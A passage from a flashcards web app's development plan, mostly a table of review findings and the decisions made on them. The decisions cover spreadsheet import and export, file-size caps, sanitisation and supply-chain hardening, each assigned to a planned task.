    worker's `globPatterns` takes every `.js` file, so the chunk is downloaded at every install and
    update. It isn't run until the page opens.
- **Simpler:**
  - no code change. Import and Export then work offline, which is worth 154 KiB;
  - make the plan's architecture line (plan:3605) and Y4's claim say "loaded when the page opens;
    precached for offline use";
  - note that Task 7's lazy-chunk e2e test blocks service workers, so it cannot see the precache;
  - Phase 4's `globIgnores` for sql.js is the model if this ever needs to change.
- **Risks:** none.


## Decisions

Made at Phase 3's start, with the listing run (`.superpowers/sdd/2026-11-30-flashcards-phase-3/listing-run.md`)
and Dan's answer to phase 3 Q&A item 2. Each claim was checked against the plan and the code, most
in a scratch clone where the re-planned listings ran. Rulings that change the spec are on the Phase 3
Q&A page's *Decided without Dan*. "Phase-end list" means the row goes on the plan's list, at its
severity, for the phase end to fix or move to Later.

| Finding | Severity | Decision | Lands in |
|---|---|---|---|
| Goal 1, reliability 12, simplicity 1 | Important | Cut the save half; Phase 7's Task 11 takes its rules (R17's chunks, R21's shown sha, never `APP_REPO`), not its code | Tasks 7a, 7b; Phase 7, Task 11 |
| Goal 2 | Important | Import gains "Download for your repo", Export's builders, Table first (Q&A R2) | Task 8a |
| Goal 3 | Important; Dan's | Dan chose A (Q&A item 2): a repo's `.xlsx` is listed as skipped, unread, saying what to do | Task 8a; spec S70 |
| Goal 4 | Important | A fixture LibreOffice wrote (the app's CSV saved as `.xlsx`); Excel and Numbers join Dan's laptop and phone checks | Task 1; Task 8a's close (*Waiting on Dan*) |
| Goal 5 | Important | The app's own CSV, saved as `.xlsx`, reads back, its `#` rows as header lines | Task 1 |
| Goal 6 | Important | Export names a file after its deck's own; Import names a single-deck file's deck after the file (Q&A R3) | Tasks 6, 8 |
| Goal 7 | Important | Re-importing an edited repo deck replaces it on the device, after asking, under its own id, rather than only warning (Q&A R3) | Task 7a |
| Goal 8 | Important | Partly: the paste names its file with `fileBase`, in NFC (held: the old slug made `Pínyìn` typed on a Mac `pi-nyi-n`); one `keepOnDevice` for both is not taken, since Paste numbers a taken name (S66) and Import asks before Replace (R21), and they share only the `LoadedDeck` literal | Task 7a |
| Goal 9 | Important | The Guide gains "Make a deck in a spreadsheet" | Task 8a |
| Goal 10 | Important | The four recipe decks go through every format and back; Anki text names what won't come back (the chemistry deck's `1)`) | Task 8 |
| Goal 11 | Minor | `make anki-check` imports the HSK sample into a note type with a field per side, and fails on an empty field; the hint names the note type; the `smiles:` warning is not taken | Task 5b, Task 8; phase-end list (the `smiles:` note) |
| Goal 12 | Important | Partly: Import refuses `*.reviews.tsv` by name, as `docs/deck-format.md` says; a renamed log and a progress file aren't sniffed | Task 6; phase-end list (the rest) |
| Goal 13, reliability 11, security F3 | Important | Task 0b (every add and DOMPurify, Tier 1) and Task 7a (Tier 1); Tasks 1 and 4 stay Tier 2; the Tier 1 line requoted | Tasks 0b, 7a; *Global Constraints* |
| Goal 14, reliability 9 | Minor, Important | Several decks' downloads on a phone need a phone: Dan's check; a `.zip` waits for its result. "Study it" and a progress line are not taken | Task 8a's close (*Waiting on Dan*); phase-end list |
| Goal 15 | Minor | A spreadsheet's relative media isn't warned about | phase-end list |
| Reliability 1, security F7 | Important | The caps: 10 MB a file; 50 MB unzipped; 50,000 rows or lines; 64 columns or sides; each checked before parsing (Q&A R1). A deck over `MAX_DECK_BYTES` at `studyHere` is not taken: the file cap bounds it | Tasks 1, 6; spec S71 |
| Reliability 2 | Important | Held (read-excel-file 9.3.17's `unzipAsync` drops its filter): Task 1 unzips the XML itself within the declared-size cap, scans each sheet's used range, and hands the library the parts uncompressed | Task 1 |
| Reliability 3 | Important | A loop, not `Math.max(...spread)`; tests at 50,000, the cap, count rows | Tasks 1, 5a |
| Reliability 4, security F6 | Important | `distinctPaths` numbers a repeat; `studyHere` refuses two decks on one path | Tasks 5a, 7a |
| Reliability 5 | Important | One transaction (`putImport`); a refusal keeps nothing and says why | Task 7a |
| Reliability 6 | Important | Replace keeps the id, so progress stays by key, and names a changed key and unmatched cards first | Task 7a |
| Reliability 7 | Important | Held (the sample deck changed in Anki text): `htmlToMarkdown` keeps a value as written; both `.xlsx` and Anki-text writers read back and name the first difference | Tasks 1, 4, 5b |
| Reliability 8 | Important | `convertDeck` and `readsBack` take the file's name | Tasks 1, 2, 3, 8 |
| Reliability 10 | Important | Other sheets, and formula and error cells, named in a warning | Task 1 |
| Reliability 13 | Minor | Task 9's test doesn't count workers | phase-end list |
| Reliability 14 | Minor | Cells written in the text format (`@`) | Task 1 |
| Reliability 15 | Minor | BOM-less UTF-16 | phase-end list |
| Security F1 | Important | `LANGUAGE_TAG`; `ttsToAnki` null; Anki text leaves a bad `tts` out with a warning; a hostile `tts` in the tests. Maths' `\href` and a `validateDeck` flag on `tts` are not taken | Tasks 4, 5b; phase-end list (maths) |
| Security F2 | Important | The formula warning counts every cell of the written file; council S14 stands (values kept, warned) | Task 8 |
| Security F4 | Important | CI's `supply` job; Dependabot's npm cooldown 14 days (Q&A R6) | Task 0 |
| Security F5 | Important | `uv lock --script`, `exclude-newer` 2026-11-22, `env -i PATH HOME`, `--locked` | Task 5b |
| Security F8 | Minor | (a) the trap and (b) `npm ci` run directly taken; (c) a changed `resolved` or `integrity`, (d) install-script flags, (e) a link's name are not | Task 0; phase-end list (c, d, e) |
| Simplicity 2 | Important | As goal 13 | Tasks 0b, 7a, 7b |
| Simplicity 3 | Important | Task 0c trims the page; a test holds lines to 160 characters and names every barrel export | Task 0c |
| Simplicity 4 | Minor | `textBlob` for the progress downloads; one `count`; the progress wording and meta readers wait for Phase 7 | Tasks 1, 7a, 7b, 8 |
| Simplicity 5 | Minor | `readSpreadsheet` goes; one switch in `readImport` | Tasks 3, 6 |
| Simplicity 6 | Minor | `separatorFromHeader` and `nameFromFile` reused; a shared `checkRows` is not taken | Task 5a |
| Simplicity 7 | Minor | One error class, `ExportError`; the writers return results | Tasks 2, 3, 8 |
| Simplicity 8 | Minor | `ExportOption.Settings` goes; Phase 4's Task 9 adds it back | Task 8; Phase 4, Task 9 |
| Simplicity 9 | Minor | `'strip'` goes | Task 5b |
| Simplicity 10 | Minor | `fileBase` in the paste, `FORMULA_START` exported, `localDeckId` reused; one rule sentence and one `localDeck` are not taken (goal 8) | Tasks 7a, 8 |
| Simplicity 11 | Minor | Not taken: the publish-date rule is the Tier 1 guard the Phase 2 end council asked for, and the only proof `--before` held | none |
| Simplicity 12 | Minor | Task 10 moves to Phase 4's end (Q&A R5) | Phase 4, phase end step 9 |
| Simplicity 13 | Minor | Task 5 splits into 5a and 5b | Tasks 5a, 5b |
| Simplicity 14 | Minor | One *Closing a task* section; applied forward notes gone | the plan |
| Simplicity 15 | Minor | The plan says the service worker precaches the lazy chunk (157 KB) | header, Task 7b |
